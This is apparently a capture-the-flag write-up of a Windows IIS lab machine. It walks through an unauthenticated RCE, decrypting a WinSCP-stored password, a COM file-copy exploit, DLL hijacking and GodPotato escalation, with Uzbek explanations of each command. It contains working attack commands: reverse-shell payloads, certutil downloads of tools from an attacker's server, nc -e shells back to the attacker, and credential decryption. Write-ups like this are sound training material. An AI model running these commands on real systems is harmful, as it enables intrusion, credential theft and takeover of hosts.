# DarkTrust — HTB Write-up

> Target: `10.129.x.x`  
> Platform: Windows Server 2025 / IIS 10.0  
> Difficulty: Medium

## Overview

DarkTrust is a Windows machine running IIS with ASP.NET Framework. The initial foothold is obtained through the NemesIIS vulnerability, which provides unauthenticated command execution as `darktrust\svc_web`.

The privilege-escalation chain is:

1. Exploit IIS with CVE-2026-142748.
2. Read the WinSCP configuration and decrypt Sarah's stored password.
3. RDP as `sarah`.
4. Abuse TrustFall (CVE-2026-88235) to copy a malicious `tzres.dll` into `C:\Windows\System32\wbem`.
5. Trigger the DLL load with `systeminfo` and obtain a shell as `NT AUTHORITY\NETWORK SERVICE`.
6. Use `SeImpersonatePrivilege` with GodPotato to obtain SYSTEM.

## Enumeration

```bash
export TARGET=10.129.x.x
export LHOST=$(ip -4 addr show tun0 | awk '/inet /{print $2}' | cut -d/ -f1)

nmap -Pn -p- --min-rate=1000 -T4 $TARGET
nmap -Pn -sC -sV -p443,3389 $TARGET
```

### Nima uchun bu komandalar ishlatildi?

- `export TARGET=...` target IP’ni o‘zgaruvchiga saqlaydi. Keyingi komandalar qisqa va xatosiz bo‘ladi.
- `ip -4 addr show tun0 ...` HTB VPN interfeysining IPv4 manzilini topib, callback uchun `LHOST` sifatida ishlatadi.
- `nmap -Pn -p-` barcha TCP portlarni tekshiradi. `-Pn` ping filtrlangan bo‘lsa ham scan qilishga majbur qiladi.
- `--min-rate=1000 -T4` scan’ni tezlashtiradi; bu faqat lab targetida ishlatiladi.
- `-sC` standart NSE scriptlarini, `-sV` esa service/version detection’ni yoqadi.
- Ikkinchi scan barcha portlarni qayta tekshirmaydi, faqat topilgan muhim portlarga chuqurroq qaraydi.

Relevant services:

```text
443/tcp  open  https  Microsoft-IIS/10.0
3389/tcp open  ms-wbt-server
```

The web server identifies itself as IIS 10.0 and ASP.NET 4.0:

```bash
curl -k -i https://$TARGET/
```

`curl` HTTP javob headerlarini ko‘rsatadi. `-k` self-signed TLS sertifikatini tekshirish xatosini chetlab o‘tadi, `-i` esa `Server: Microsoft-IIS/10.0` va ASP.NET version headerlarini ko‘rsatadi.

## Foothold — NemesIIS

Clone the lab PoC:

```bash
git clone --depth 1 \
  https://github.com/dinosn/CVE-2026-142748-htb-lab \
  /tmp/darktrust-poc
```

Run it against the HTTPS target. The `--insecure` option is required because the certificate is self-signed:

```bash
python3 /tmp/darktrust-poc/poc.py \
  --target https://$TARGET \
  --callback $LHOST:8000 \
  --shell $LHOST:4444 \
  --insecure
```

Bu PoC ikki local socket ochadi: `8000` target ikkinchi bosqich payloadini yuklashi uchun, `4444` esa reverse command shell uchun. `--callback` targetga payload qayerdan yuklanishini, `--shell` esa target qaysi manzilga qaytishini bildiradi. `--insecure` HTTPS self-signed sertifikatini qabul qiladi. Serverning `500 Internal Server Error` javobi bu exploit uchun normal; muhim natija — shell callback kelishidir.

The target connects back with a command shell:

```cmd
whoami
```

```text
darktrust\svc_web
```

The user flag is located at:

```cmd
type C:\Users\svc_web\Desktop\user.txt
```

`type` Windows’da fayl mazmunini terminalga chiqaradi. Bu bosqichda shell IIS application pool identity ostida ishlagani uchun user flag’ni o‘qish mumkin.

```text
84aa7e8f863879f72339bfdad87xxxxx
```

## WinSCP Credential Discovery

The service account can read the WinSCP configuration:

```cmd
type "C:\Program Files\WinSCP\WinSCP.ini"
```

WinSCP’ning portable/configuration mode fayli dastur papkasida saqlangan. `type` orqali session nomi, username, host va reversible encrypted password olinadi.

The relevant session contains an encrypted password:

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
```

WinSCP uses reversible encryption when no master password is configured. The password can be decrypted locally with the Metasploit WinSCP parser:

```bash
ruby -e 'require "/usr/share/metasploit-framework/lib/rex/parser/winscp"; include Rex::Parser::WinSCP; puts decrypt_password(ARGV[0], "sarahdc.darktrust.htb")' \
'A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53'
```

Bu Ruby one-liner Metasploit’ning WinSCP parserini yuklaydi. `decrypt_password` encrypted qiymatni va WinSCP ishlatgan key’ni (`username + hostname`) qabul qiladi. Natijada plaintext lab paroli chiqadi.

The decrypted lab password is:

```text
eHZGymcLkQnN7!
```

Verify RDP access:

```bash
nxc rdp $TARGET -u sarah -p 'eHZGymcLkQnN7!'
```

`nxc rdp` credentialni RDP orqali tekshiradi. Bu GUI ochmasdan parol to‘g‘ri yoki noto‘g‘riligini bilish uchun ishlatiladi.

Connect with FreeRDP:

```bash
xfreerdp /v:$TARGET /u:sarah /p:'eHZGymcLkQnN7!' /cert:ignore
```

`xfreerdp` haqiqiy Windows desktop/RDP session ochadi. `-v` targetni, `/u` username’ni, `/p` parolni ko‘rsatadi. `/cert:ignore` labdagi self-signed RDP certificate sababli chiqadigan warning’ni chetlab o‘tadi.

## TrustFall — Arbitrary SYSTEM File Copy

TrustFall abuses the CBS Session COM interface to copy files as TrustedInstaller/SYSTEM. Compile the PoC:

```bash
git clone --depth 1 \
  https://github.com/crisprss/CVE-2026-88235 \
  /tmp/trustfall

x86_64-w64-mingw32-gcc -O2 \
  -o /tmp/trustfall/poc.exe \
  /tmp/trustfall/src/poc.c -lole32 -luuid -municode
```

`x86_64-w64-mingw32-gcc` Linux’dan Windows x64 executable kompilyatsiya qiladi. `-lole32` va `-luuid` COM API va UUID funksiyalari uchun kerak; `-municode` Windows Unicode entry point’ni yoqadi. Natijada targetda ishlaydigan `poc.exe` hosil bo‘ladi.

Create a reverse-shell DLL. The DLL will be loaded by `systeminfo`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=$LHOST LPORT=9001 \
  -f dll -o /tmp/trustfall/tzres.dll
```

`msfvenom` Windows x64 DLL payload yaratadi. `LHOST` va `LPORT` callback manzilini belgilaydi. `tzres.dll` nomi ataylab tanlangan, chunki `systeminfo` shu nomdagi DLL’ni yuklashga urinadi.

Serve the files:

```bash
mkdir -p /tmp/darktrust-share
cp /tmp/trustfall/poc.exe /tmp/trustfall/tzres.dll /tmp/darktrust-share/
cd /tmp/darktrust-share
python3 -m http.server 8888
```

Python HTTP server targetga fayllarni oddiy HTTP orqali yuklash imkonini beradi. Serverni ishga tushirgan terminalni ochiq qoldirish kerak.

From the RDP PowerShell session, download both files:

```powershell
certutil -urlcache -split -f http://10.10.x.x:8888/poc.exe C:\Users\Public\poc.exe
certutil -urlcache -split -f http://10.10.x.x:8888/tzres.dll C:\Users\Public\tzres.dll
```

`certutil` Windows’ning mavjud binary’si bo‘lib, HTTP’dan fayl yuklay oladi. `-f` mavjud faylni overwrite qiladi, `-split` download’ni bo‘lib saqlaydi, `-urlcache` esa URL cache mexanizmidan foydalanadi. `10.10.x.x` o‘rniga o‘z VPN IP’ingiz yoziladi.

Use TrustFall to copy the DLL into the protected WBEM directory:

```powershell
C:\Users\Public\poc.exe copy `
  --src C:\Users\Public\tzres.dll `
  --dst C:\Windows\System32\wbem\tzres.dll
```

Bu buyruq TrustFall PoC’ga `CopyData` operatsiyasini beradi. Oddiy user yozolmaydigan WBEM papkasiga faylni TrustedInstaller/SYSTEM kontekstida nusxalaydi. PowerShell’dagi backtick (`) qatorni davom ettirish uchun ishlatilgan.

Expected result:

```text
[*] COPY DATA SUCCESS
target-exists: yes
```

## DLL Hijacking — Network Service

Start a listener on Kali:

```bash
nc -lvnp 9001
```

`nc` 9001-portda reverse shell kutadi. Listener payload yaratilganda ko‘rsatilgan `LPORT=9001` bilan bir xil bo‘lishi shart.

Trigger the DLL load from the RDP session:

```powershell
systeminfo
```

`systeminfo` ishga tushganda Windows Time Zone komponenti bilan bog‘liq `tzres.dll` yuklanadi. Biz joylashtirgan DLL reverse shell ochadi; RPC error chiqishi exploit muvaffaqiyatsiz bo‘lganini anglatmaydi — callback listener’da paydo bo‘lishi kerak.

The callback arrives as:

```cmd
whoami
```

```text
nt authority\network service
```

Confirm the required impersonation privilege:

```cmd
whoami /priv
```

`whoami /priv` joriy token privilege’larini ko‘rsatadi. `SeImpersonatePrivilege` enabled bo‘lsa, service account boshqa privileged process tokenini impersonate qila oladi.

The important entry is:

```text
SeImpersonatePrivilege    Enabled
```

## GodPotato — SYSTEM

Download GodPotato and Netcat into the HTTP server directory:

```bash
wget -O /tmp/darktrust-share/gp.exe \
  https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe

wget -O /tmp/darktrust-share/nc.exe \
  https://github.com/int0x33/nc.exe/raw/master/nc64.exe
```

Bu ikki `wget` command GodPotato va Windows x64 Netcat’ni local HTTP server papkasiga olib keladi. Keyin Network Service shell ularni `certutil` bilan targetga yuklaydi.

Download them from the Network Service shell. Use `http://` without escaping the slashes:

```cmd
certutil -urlcache -split -f http://10.10.x.x:8888/gp.exe C:\Users\Public\gp.exe
certutil -urlcache -split -f http://10.10.x.x:8888/nc.exe C:\Users\Public\nc.exe
```

Start a second listener:

```bash
nc -lvnp 9002
```

Bu ikkinchi listener SYSTEM shell uchun ishlatiladi. 9001 listener avvalgi Network Service shell uchun edi; yangi shell bilan portni aralashtirmaslik kerak.

Run GodPotato:

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c C:\Users\Public\nc.exe 10.10.x.x 9002 -e cmd.exe"
```

GodPotato `SeImpersonatePrivilege` orqali SYSTEM tokenini topadi. `-cmd` bilan berilgan command SYSTEM kontekstida ishga tushadi va Netcat orqali yangi shell’ni 9002-portga yuboradi.

The new shell is SYSTEM:

```cmd
whoami
```

```text
nt authority\system
```

Read the root flag:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

Avval `whoami` natijasi `nt authority\system` ekanini tekshirish kerak. Shundan keyin Administrator desktop’iga tegishli root flag o‘qiladi.

```text
9b30596aa25a40b863ec9b1099exxxxx
```

## Flags

| Flag | Value |
|---|---|
| User | `84aa7e8f863879f72339bfdad87xxxxx` |
| Root | `9b30596aa25a40b863ec9b1099exxxxx` |

## Lessons Learned

- Legacy ASP.NET request handling can expose powerful pre-authentication attack paths.
- Credentials stored in WinSCP configuration files should always be protected with a master password.
- Interactive-only COM permissions can become dangerous when a low-privileged RDP account is available.
- `SeImpersonatePrivilege` remains a critical Windows privilege-escalation primitive.
- Reverse-shell payloads and lab credentials should never be reused outside an authorized environment.

